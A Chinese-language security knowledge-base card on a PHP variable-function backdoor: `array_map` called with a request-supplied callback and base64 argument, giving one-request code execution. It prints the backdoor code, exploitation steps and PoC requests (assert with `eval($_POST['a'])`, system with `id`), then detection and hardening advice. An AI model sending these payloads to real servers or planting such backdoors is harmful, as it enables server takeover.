---
id: web-php-rce-variable-function-array-map-request-callback-base64-backdoor
title: PHP 变量函数后门：$authcheck="array_map" 后 $authcheck($_REQUEST['authcode'],base64_decode($_REQUEST['auth']))，回调名与 base64 代码全请求可控一步 RCE
type: scenario
domain: web
path: web/php/rce
technique: php-variable-function-array-map-request-callback-base64-backdoor
tags:
- php
- rce
- backdoor
- variable-function
- array-map
- assert
- base64
- webshell
- code-audit
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: verifier-V1283
  verified_at: '2026-12-15T03:18:37+08:00'
  notes: 已对照 content.md 与截图核对：api.inc.php 中 $authcheck="array_map" 与第 51 行 $authcheck($_REQUEST['authcode'],(array)base64_decode($_REQUEST['auth'])) 与原文一致；D盾报『内藏变量函数后门 array_map』、?authcode=assert&auth=ZXZhbCgkX1BPU1RbJ2EnXSk7（base64 解码为 eval($_POST['a']);）及蚁剑连接截图均核对一致；assert 字符串求值对 PHP 版本/zend.assertions 的说明为补充的通用知识，原文未提版本；未本机复现。
url: /docs/web/php/rce/web-php-rce-variable-function-array-map-request-callback-base64-backdoor/
draft: false
kb_aliases:
- 变量函数后门 array_map
- authcode=assert 后门
- array_map 回调名可控
- $authcheck 后门
- base64 参数 assert 一句话
- PHP 变量函数 RCE 后门
---

## 一句话结论

源码里有 `$authcheck = "array_map";` 与 `$authcheck($_REQUEST['authcode'], (array)base64_decode($_REQUEST['auth']));` 这种写法时，请求参数同时控制了回调函数名（`authcode`）和传给它的参数（`auth` 经 base64 解码）：`?authcode=assert&auth=ZXZhbCgkX1BPU1RbJ2EnXSk7`（即 `eval($_POST['a']);` 的 base64）就能让 `assert()` 执行任意 PHP 代码，得到一个可被蚁剑直接连接的一句话。

## 原理

- **后门代码形态**（放在多个页面都会 `include` 的公共文件里，如 `api.inc.php`）：

  ```php
  $authcheck = "array_map";                                           // 函数名先存进变量
  ...
  $authcheck($_REQUEST['authcode'], (array)base64_decode($_REQUEST['auth']));  // 再用变量当函数名调用
  ```

- **为什么是变量函数**：PHP 中 `$authcheck(...)` 会把变量里的字符串当函数名调用，等价于 `array_map(...)`；`array_map(callable, array)` 会把数组每个元素传给 callable 执行。写后门的人本来想“校验登录”，结果全局的 `authcode`/`auth` 两个请求参数都被拿去当实参。
- **完整利用链**：`authcode=assert` 作为回调名；`auth` 的 base64 解出来是 `eval($_POST['a']);`（强转成数组后作为 `array_map` 的唯一元素）。PHP 5.x/7.x 且 `zend.assertions=1` 时，`assert('字符串')` 会把字符串当 PHP 代码求值，于是执行 `eval($_POST['a'])`，POST 的 `a` 就是想执行的代码 → 蚁剑等工具可直接连这个 URL 当一句话用。
- **静态查杀点**：D盾把该文件报为「内藏变量函数后门 array_map：`$authcheck($_REQUEST['authco…`」（级别 4），即检测到“字符串函数名存变量再调用 + 请求可控参数”。原文用这种扫描在拿到源码后很快找出了该后门。
- **可替换回调**：`authcode` 并不限于 `assert`——传 `system`/`passthru`/`exec`/`shell_exec` 时 `array_map` 会把 base64 解出的命令字符串交给它们执行（如 `authcode=system&auth=aWQ=` 执行 `id`）；PHP 8 里 `assert` 不再对字符串求值，改用这些回调即可。

## 触发条件

- 源码中存在“把请求参数当函数名调用”的后门或缺陷（`$f = 'array_map'; $f($_REQUEST['...'], ...)`，或 `call_user_func($_GET[...], ...)` 等同构写法）。
- 攻击者可访问该 PHP 文件并在 GET/POST 中携带对应参数。
- 用 `assert` 回调时要求 PHP 5.x/7.x 且 `zend.assertions=1`、assert 未被禁用；否则换 `system`/`passthru` 等回调。
- `disable_functions` 未禁用所用回调函数。

## 利用步骤

1. 拿到源码后静态扫描/审计共享 include 文件：查找 `$_REQUEST[...]`/`$_GET[...]` 进入可调用函数名变量、`array_map`、`call_user_func` 等模式；D盾 会报“变量函数后门”。
2. 确认调用点：第一个参数是否来自请求（本例 `$_REQUEST['authcode']`），第二个参数是否 `base64_decode($_REQUEST['auth'])` 并强转数组。
3. 构造一个请求：`/api.inc.php?authcode=assert&auth=ZXZhbCgkX1BPU1RbJ2EnXSk7`（base64 → `eval($_POST['a']);`）。
4. 用蚁剑以该 URL 连接（POST 参数 `a`）；或直接 POST `a=phpinfo();` 验证，再执行命令。
5. 备选：`authcode=system&auth=aWQ=`（base64 → `id`）之类用其他函数回调执行命令；PHP 8 环境必须走这类回调。

## PoC

```http
GET /api.inc.php?authcode=assert&auth=ZXZhbCgkX1BPU1RbJ2EnXSk7 HTTP/1.1
Host: <target>
```

```text
# auth 解码后为 eval($_POST['a']);
# 随后 POST a=phpinfo(); 或 a=system('id'); 即可执行
```

```http
# 不依赖 assert 的等价回调（base64("id") = aWQ=）
GET /api.inc.php?authcode=system&auth=aWQ= HTTP/1.1
Host: <target>
```

原文复现：D盾扫描发现后门，用 `?authcode=assert&auth=ZXZhbCgkX1BPU1RbJ2EnXSk7` 成功执行并在蚁剑中连上（有截图）；未在本机复现。

## 变体与关联

- 同 sink（array_map 回调 / 可控 callable）既有卡：[[web-php-rce-class-array-map-assert-webshell]]（类封装后 `array_map(assert, $_POST)`，回调固定为 assert）、[[web-php-rce-assert-oneshell-request-waf-callback-base64-bypass]]（已有 assert 一句话 + WAF 绕过的场景）、[[web-php-rce-webshell-obscure-callback-uintersect]]（冷门回调函数）、[[web-php-rce-pbootcms-v209-siteinfo-iflabel-getallheaders-assert-callback]]（模板注入场景下从请求头取 assert 回调）——本卡的区别是后门代码里“函数名本身来自请求参数”的变量函数写法，一次请求即可自选回调与 base64 代码。
- 变体：`authcode` 换 `system`/`passthru`/`exec`；`auth` 换 base64 编码的 PHP 代码或命令；同构写法还有 `$f = $_REQUEST['fn']; $f(...)`、`call_user_func($_GET['f'], ...)`、`preg_replace_callback` 等。
- 同批源码里另有 `$file=$_GET['file']; include $file;` 的 LFI 与上传后缀判断失效（`if ($ext=='png'||...){$ext='png';}` 不拒绝其它后缀），属其它入口。

## 检测与防御

- 静态扫描：搜索 `array_map`/`call_user_func*`/`preg_replace_callback` 调用中函数名来自 `$_REQUEST`/`$_GET`/`$_POST` 的写法；D盾“变量函数后门”规则可识别此类模式。
- 代码规范：任何可调用函数名必须来自服务端白名单，禁止把请求参数直接当 callable；审查所有公共 include 文件。
- PHP 配置：生产环境 `zend.assertions=-1` 关闭 assert 字符串求值；`disable_functions` 覆盖 assert/system 等高危函数（注意 assert 不是普通函数，需用 zend.assertions 配置）。
- 收到 `authcode=assert`、`auth=`+base64 之类参数的请求应告警；排查 webshell 连接特征。
